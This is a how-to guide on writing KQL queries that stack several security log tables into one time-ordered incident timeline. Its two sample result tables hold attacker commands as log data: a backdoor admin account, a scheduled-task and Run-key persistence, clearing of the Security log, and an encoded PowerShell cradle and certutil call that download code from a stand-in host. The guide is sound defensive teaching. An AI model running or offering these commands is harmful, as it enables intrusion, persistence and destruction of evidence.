---
title: How to build an incident timeline
group: How to
summary: One query that pulls the events of an incident from several tables into a single, sorted timeline with the same columns - time, host, account, what happened and the detail - ready to paste into a report.
---
**The job:** when an investigation touches several data sources, you need one list, in time order, of everything that happened. The trick is to make every table look the same before you stack them with `union`.

## Pick the columns

Every row of the timeline gets the same five columns:

| Column | Holds |
|---|---|
| `Time` | when it happened (UTC) |
| `Host` | the computer, or the IP address for sign-ins |
| `Account` | who did it |
| `Event` | a short label you choose |
| `Detail` | the command line, message or value that matters |

## Write one block per source

Each block filters its own table to the incident and `project`s it into the five columns. Keep the scope (time window, host, account) in `let`s at the top, so the same query works for the next incident. This one covers the break-in on the database server:

```kql
let start = datetime(2026-12-12 01:00);
let stop = datetime(2026-12-12 02:00);
let host = "SRV-DB01.corp.example.org";
let attacker = "203.0.113.9";
let Failures = SecurityEvent
    | where TimeGenerated between (start .. stop) and Computer == host and EventID == 4625 and IpAddress == attacker
    | summarize Time = min(TimeGenerated), Count = count(), Accounts = dcount(TargetUserName), Last = max(TimeGenerated)
    | project Time, Host = host, Account = "", Event = "failed logons (first)",
              Detail = strcat(Count, " failures against ", Accounts, " account names until ", format_datetime(Last, "HH:mm:ss"));
let Logons = SecurityEvent
    | where TimeGenerated between (start .. stop) and Computer == host and EventID == 4624 and IpAddress == attacker
    | project Time = TimeGenerated, Host = Computer, Account, Event = "logon", Detail = strcat("logon type ", LogonType, " from ", IpAddress);
let Processes = SecurityEvent
    | where TimeGenerated between (start .. stop) and Computer == host and EventID == 4688 and Account == "CORP\\backupadmin"
    | project Time = TimeGenerated, Host = Computer, Account, Event = "process", Detail = CommandLine;
let Changes = SecurityEvent
    | where TimeGenerated between (start .. stop) and Computer == host and EventID in (4720, 4732, 4698, 1102)
    | project Time = TimeGenerated, Host = Computer, Account, Event = tostring(split(Activity, " - ")[1]),
              Detail = coalesce(MemberName, TargetAccount, TaskName);
union Failures, Logons, Processes, Changes
| sort by Time asc
```

```text
Time                 | Host                      | Account          | Event                                                 | Detail
---------------------+---------------------------+------------------+-------------------------------------------------------+-----------------------------------------------------------------------------------------------------
2026-12-12T01:03:05Z | SRV-DB01.corp.example.org |                  | failed logons (first)                                 | 220 failures against 8 account names until 01:17:27
2026-12-12T01:17:38Z | SRV-DB01.corp.example.org | CORP\backupadmin | logon                                                 | logon type 10 from 203.0.113.9
2026-12-12T01:18:18Z | SRV-DB01.corp.example.org | CORP\backupadmin | process                                               | cmd.exe
2026-12-12T01:18:53Z | SRV-DB01.corp.example.org | CORP\backupadmin | process                                               | whoami /all
2026-12-12T01:19:14Z | SRV-DB01.corp.example.org | CORP\backupadmin | process                                               | net user svc-backup2 Winter2026! /add
2026-12-12T01:19:15Z | SRV-DB01.corp.example.org | CORP\backupadmin | A user account was created.                           | SRV-DB01\svc-backup2
2026-12-12T01:19:48Z | SRV-DB01.corp.example.org | CORP\backupadmin | process                                               | net localgroup administrators svc-backup2 /add
2026-12-12T01:19:49Z | SRV-DB01.corp.example.org | CORP\backupadmin | A member was added to a security-enabled local group. | SRV-DB01\svc-backup2
2026-12-12T01:20:48Z | SRV-DB01.corp.example.org | CORP\backupadmin | process                                               | schtasks /create /tn "Windows Update Helper" /tr "C:\ProgramData\updhelp.exe" /sc onlogon /ru SYSTEM
2026-12-12T01:20:49Z | SRV-DB01.corp.example.org | CORP\backupadmin | A scheduled task was created.                         | \Windows Update Helper
2026-12-12T01:21:58Z | SRV-DB01.corp.example.org | CORP\backupadmin | process                                               | wevtutil cl Security
2026-12-12T01:21:59Z | SRV-DB01.corp.example.org | CORP\backupadmin | The audit log was cleared.                            |
(12 rows)
```

Notes on the techniques:

- **Summarize noisy sources.** 220 failed logons would bury everything else, so the first block turns them into one row with a count.
- **`coalesce()`** picks the first non-empty column, because each event type keeps its detail in a different place.
- **`split(Activity, " - ")[1]`** turns `"4720 - A user account was created."` into a readable label.
- **The same column names in every block** are what make `union` line them up.

## Across products

The same pattern joins Defender and Sentinel tables. Defender calls its time column `Timestamp` and its host `DeviceName`, so rename them in the `project`:

```kql
let host = "ws-07.corp.example.org";
let start = datetime(2026-12-10 14:15);
let stop = datetime(2026-12-10 14:30);
union
    (DeviceProcessEvents | where DeviceName == host and Timestamp between (start .. stop)
        | project Time = Timestamp, Host = DeviceName, Account = AccountName, Event = strcat("process: ", FileName), Detail = ProcessCommandLine),
    (DeviceNetworkEvents | where DeviceName == host and Timestamp between (start .. stop)
        | summarize Time = min(Timestamp), Count = count() by Host = DeviceName, InitiatingProcessFileName, RemoteUrl
        | project Time, Host, Account = "", Event = strcat("network: ", InitiatingProcessFileName), Detail = strcat(RemoteUrl, " (", Count, iff(Count == 1, " connection)", " connections)"))),
    (DeviceRegistryEvents | where DeviceName == host and Timestamp between (start .. stop)
        | project Time = Timestamp, Host = DeviceName, Account = "", Event = "registry", Detail = strcat(RegistryValueName, " = ", RegistryValueData))
| sort by Time asc, Event asc
| project Time, Event, Account, Detail
```

```text
Time                 | Event                   | Account | Detail
---------------------+-------------------------+---------+------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
2026-12-10T14:18:07Z | process: OUTLOOK.EXE    | hana    | "OUTLOOK.EXE"
2026-12-10T14:21:07Z | process: WINWORD.EXE    | hana    | "WINWORD.EXE" /n "C:\Users\hana\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\Q4KX2\Invoice_Dec2026.docm"
2026-12-10T14:21:26Z | process: powershell.exe | hana    | powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAHUAcABkAGEAdABlAC4AZQB4AGEAbQBwAGwAZQAuAG4AZQB0AC8AYQAnACkA
2026-12-10T14:21:28Z | network: powershell.exe |         | cdn-update.example.net (1 connection)
2026-12-10T14:21:47Z | process: certutil.exe   | hana    | certutil.exe -urlcache -split -f https://cdn-update.example.net/a.dll C:\Users\hana\AppData\Roaming\a.dll
2026-12-10T14:21:48Z | network: certutil.exe   |         | cdn-update.example.net (1 connection)
2026-12-10T14:22:10Z | process: rundll32.exe   | hana    | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start
2026-12-10T14:22:17Z | network: rundll32.exe   |         | cdn-update.example.net (2 connections)
2026-12-10T14:22:37Z | process: reg.exe        | hana    | reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OneDriveSync /d "rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start" /f
2026-12-10T14:22:37Z | registry                |         | OneDriveSync = rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start
2026-12-10T14:23:07Z | process: whoami.exe     | hana    | whoami.exe /groups
2026-12-10T14:23:21Z | process: nltest.exe     | hana    | nltest.exe /domain_trusts
(12 rows)
```

## Into a report

The web UI's **Export to CSV** (or **Copy query results**) gives you a table you can paste into a report or ticket. Keep the query with it: anyone who re-runs it sees exactly what you saw.
